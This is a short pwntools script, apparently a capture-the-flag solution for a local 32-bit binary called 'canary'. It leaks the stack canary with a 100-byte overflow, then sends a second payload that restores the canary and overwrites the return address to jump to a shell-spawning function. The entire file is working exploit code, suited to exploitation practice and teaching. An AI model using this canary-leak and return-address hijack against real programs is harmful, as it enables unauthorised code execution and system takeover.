from pwn import*

p=process('./canary')
elf=ELF('./canary')

payload=b'a'*100

p.sendline(payload)

p.recvuntil('a'*100)

canary=p.recv(4)
canary=canary.ljust(4,b'\x00')
canary=u32(canary)-0xa
get_shell=elf.sym['getshell']
payload=b'a'*100+p32(canary)+b'a'*12+p32(0x080491B6)
p.sendline(payload)
p.interactive()

